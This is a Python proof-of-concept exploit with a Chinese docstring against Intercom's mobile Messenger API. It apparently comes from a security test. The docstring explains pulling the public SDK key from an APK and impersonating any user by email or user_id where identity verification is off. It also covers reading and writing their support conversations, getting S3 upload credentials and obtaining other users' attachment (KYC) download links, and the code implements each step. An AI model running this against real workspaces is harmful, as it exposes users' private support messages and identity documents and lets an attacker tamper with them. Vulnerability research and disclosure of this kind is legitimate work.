#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Intercom 移动端 Messenger 冒名 + 附件面（email / user_id 即身份）
=====================================================================
类: broken-authentication + cross-user data exposure (IDOR)
实测: 2026-11-10，工作区 config.identity_verification_enabled=false 时可用。

面 A：会话读写冒名
  仅凭目标 email（或业务侧 user_id UUID）POST /messenger/mobile/conversations/{id}
  → 200，读到该用户全部支持会话；/reply 可写。

面 B：附件上传 + 跨用户附件下载链接
  POST /messenger/mobile/uploads 只用 App 内公开的 android_sdk Basic key，
  不需要任何用户凭据，返回：
    public_url      单次签名下载链接（expires+signature+req 为一次性 token）
    key             对象 key
    aws_access_key / policy / signature / acl  → S3 policy 直传凭据
  用该 policy multipart POST 到 https://uploads.intercomcdn.eu → 201 落地。
  再把 public_url 以 blocks:[{type:"image",url:...}] 挂进会话 /reply，
  服务端按对象 key 重签 → 会话里长期保存的签名 URL。
  因此「知道目标 email」= 能读其会话 = 能拿到其上传的 KYC 补件/申诉附件下载链接。

前置条件
--------
1. APP_ID   目标 workspace/app id
2. SDK_KEY  "android_sdk-<hex>"，APK 内公开 key：
            unzip app.apk && grep -rao 'android_sdk-[0-9a-f]*' classes*.dex
            （反汇编 smali 里搜 android_sdk- / Intercom.client().initialize）
3. 主机     https://<APP_ID>-android.mobile-messenger.eu.intercom.io   (EU)
            https://<APP_ID>-android.mobile-messenger.intercom.io      (US)
4. 校验关闭 响应/config 里 "identity_verification_enabled": false
            （web 工作区常见仍强制 user_hash → 403 missing_user_hash，只有移动端缺）

认证方式
--------
Authorization: Basic base64(APP_ID + ":" + SDK_KEY)   —— 全 App 通用，与用户无关
请求体再自报一个 user 对象：
    {"app_id": "<APP_ID>", "user": {"email": "victim@example.com", "type": "user"}}
或  {"app_id": "<APP_ID>", "user": {"user_id": "<业务侧 UUID>", "type": "user"}}
服务端拿它解析 contact，不校验调用者身份 → 可读可写该用户全部支持会话。

判据
----
面 A：
  · 200 + conversation_parts / conversation_page.conversations 里有目标正文 → 读到
  · reply 200 且消息出现在会话里 → 写到（完整冒名）
  · 404 且与随机 conv id 的 404 逐字节同形 → email/user_id 与该会话不匹配（身份过滤生效）
  · 403 且 body 含 missing_user_hash → 该工作区开了校验，此链路不通
面 B：
  · /uploads 200 且 JSON 含 public_url + aws_access_key + policy + signature → 上传面开放
  · S3 POST 201 且 ETag == 本地文件 md5 → 对象真实落地
  · 匿名 GET public_url 200 且字节一致 → 下载链路有效（req 一次性，GET 一次即失效）
  · email-only 读会话，正文里出现该附件的重签 URL → 跨用户附件暴露成立

复测顺序（重要）
----------------
新 upload → S3 POST → reply 挂 image block → 不要先 GET public_url
→ 用 email-only 身份读会话取重签 URL → 匿名 GET 该 URL 取字节
（基线里 public_url 的 req 已被匿名 GET 消耗，之后从会话读到的重签 URL 立刻 410）

注意
----
* 只用自建 A/B 身份做验证，不要读/写真实用户会话与附件（读=泄露，写=篡改）。
* 别把 public_url 当长期链接：req 是一次性 token，消费即 410。
* 同一 contact 的 user_id 与 email 是两把钥匙；业务后端（如 cash-api）的 user_id UUID 可直接复用。
"""
import argparse, base64, hashlib, json, os, sys, uuid

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

PATHS = {
    "inbox":   "/messenger/mobile/conversations/inbox",
    "create":  "/messenger/mobile/conversations",
    "uploads": "/messenger/mobile/uploads",
}
S3_HOST = "https://uploads.intercomcdn.eu"


def build(host):
    return host if host.startswith("http") else "https://" + host


def hdrs(app, key):
    token = base64.b64encode(("%s:%s" % (app, key)).encode()).decode()
    return {
        "Authorization": "Basic " + token,
        "Content-Type": "application/json",
        "Accept": "application/json",
    }


def user_obj(args):
    if args.user_id and args.email:
        return {"user_id": args.user_id, "email": args.email, "type": "user"}
    if args.user_id:
        return {"user_id": args.user_id, "type": "user"}
    if args.email:
        return {"email": args.email, "type": "user"}
    sys.exit("need --email or --user-id")


def call(args, path, body):
    r = requests.post(args.base + path, headers=hdrs(args.app, args.key),
                      data=json.dumps(body), timeout=args.timeout)
    print("[%s] %dB  POST %s" % (r.status_code, len(r.content), path))
    if r.status_code == 403 and "missing_user_hash" in r.text:
        print("  !! 工作区要求 user_hash（identity verification 开启）——此路由不通")
    if r.status_code == 404:
        print("  404：该 email/user_id 与该 conversation 不匹配，或 conversation 不存在"
              "（与随机 id 的 404 同形即说明身份过滤生效）")
    if r.status_code == 410:
        print("  410：签名链接的 req 是一次性 token，已被消费——重走上传链")
    return r


def cmd_config(args):
    r = requests.get(args.base + "/messenger/mobile/config",
                     headers=hdrs(args.app, args.key), timeout=args.timeout)
    print(r.status_code, r.text[:1200])


def cmd_create(args):
    if not args.text:
        sys.exit("create needs --text")
    body = {"app_id": args.app, "user": user_obj(args),
            "blocks": [{"type": "paragraph", "text": args.text}],
            "client_assigned_uuid": str(uuid.uuid4())}
    r = call(args, PATHS["create"], body)
    print(r.text[:600])


def cmd_inbox(args):
    r = call(args, PATHS["inbox"], {"app_id": args.app, "user": user_obj(args)})
    print(r.text if args.raw else r.text[:1200])


def cmd_read(args):
    if not args.conv:
        sys.exit("need --conv")
    r = call(args, "/messenger/mobile/conversations/%s" % args.conv,
             {"app_id": args.app, "user": user_obj(args)})
    print(r.text if args.raw else r.text[:1500])


def cmd_reply(args):
    if not args.conv:
        sys.exit("need --conv")
    if args.image_url:
        blocks = [{"type": "image", "url": args.image_url,
                   "width": args.width, "height": args.height}]
    else:
        if not args.text:
            sys.exit("reply needs --text or --image-url")
        blocks = [{"type": "paragraph", "text": args.text}]
    body = {"app_id": args.app, "user": user_obj(args), "message_type": "comment",
            "blocks": blocks, "client_assigned_uuid": str(uuid.uuid4())}
    r = call(args, "/messenger/mobile/conversations/%s/reply" % args.conv, body)
    print(r.text[:800])


def cmd_upload(args):
    """面 B-1：取服务端代持的 S3 直传凭据 + 单次签名下载 URL。用户凭据非必需。"""
    path = args.file or "probe.png"
    size = args.size if args.size is not None else (
        os.path.getsize(path) if os.path.exists(path) else 0)
    body = {
        "app_id": args.app,
        "user": user_obj(args),
        "upload": {"original_filename": os.path.basename(path),
                   "size_in_bytes": size,
                   "content_type": args.content_type},
        "include_metadata": True,
    }
    r = call(args, PATHS["uploads"], body)
    j = r.json()
    for k in ("public_url", "key", "aws_access_key", "acl", "success_action_status"):
        if k in j:
            print("  %-22s %s" % (k, j[k]))
    if args.out:
        with open(args.out, "w") as f:
            json.dump(j, f, ensure_ascii=False, indent=2)
        print("  saved ->", args.out)


def cmd_s3put(args):
    """面 B-2：用 upload 返回的 policy 直传对象到 uploads.intercomcdn.eu。"""
    with open(args.out) as f:
        j = json.load(f)
    path = args.file or "probe.png"
    with open(path, "rb") as f:
        data = f.read()
    print("local md5:", hashlib.md5(data).hexdigest())
    fields = {
        "key": j["key"],
        "acl": j.get("acl", "private"),
        "Content-Type": args.content_type,
        "AWSAccessKeyId": j["aws_access_key"],
        "policy": j["policy"],
        "signature": j["signature"],
        "success_action_status": str(j.get("success_action_status", "201")),
        "x-amz-meta-safe_app_id": j.get("app_id", args.app),
    }
    r = requests.post(S3_HOST, data=fields,
                      files={"file": (os.path.basename(path), data, args.content_type)},
                      timeout=args.timeout)
    print("[%s] %dB  ETag=%s" % (r.status_code, len(r.content), r.headers.get("ETag")))
    print(r.text[:400])
    # 判据：201 且 ETag（去引号）== 本地 md5


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["config", "inbox", "read", "reply", "create",
                                     "upload", "s3put"])
    ap.add_argument("--app", default=os.environ.get("APP_ID"))
    ap.add_argument("--key", default=os.environ.get("SDK_KEY"))
    ap.add_argument("--host", default=None,
                    help="默认 <app>-android.mobile-messenger.eu.intercom.io")
    ap.add_argument("--email")
    ap.add_argument("--user-id", dest="user_id")
    ap.add_argument("--conv", help="conversation id")
    ap.add_argument("--text", default=None)
    ap.add_argument("--image-url", dest="image_url", default=None)
    ap.add_argument("--width", type=int, default=1)
    ap.add_argument("--height", type=int, default=1)
    ap.add_argument("--file", default=None, help="本地文件（upload/s3put）")
    ap.add_argument("--size", type=int, default=None)
    ap.add_argument("--content-type", dest="content_type", default="image/png")
    ap.add_argument("--out", default=None, help="upload 响应落盘 / s3put 读取")
    ap.add_argument("--timeout", type=int, default=30)
    ap.add_argument("--raw", action="store_true", help="打印完整响应体")
    args = ap.parse_args()

    if not args.app or not args.key:
        sys.exit("need --app/APP_ID and --key/SDK_KEY")
    args.base = build(args.host or ("%s-android.mobile-messenger.eu.intercom.io" % args.app))

    {"config": cmd_config, "create": cmd_create, "inbox": cmd_inbox,
     "read": cmd_read, "reply": cmd_reply, "upload": cmd_upload,
     "s3put": cmd_s3put}[args.mode](args)


if __name__ == "__main__":
    main()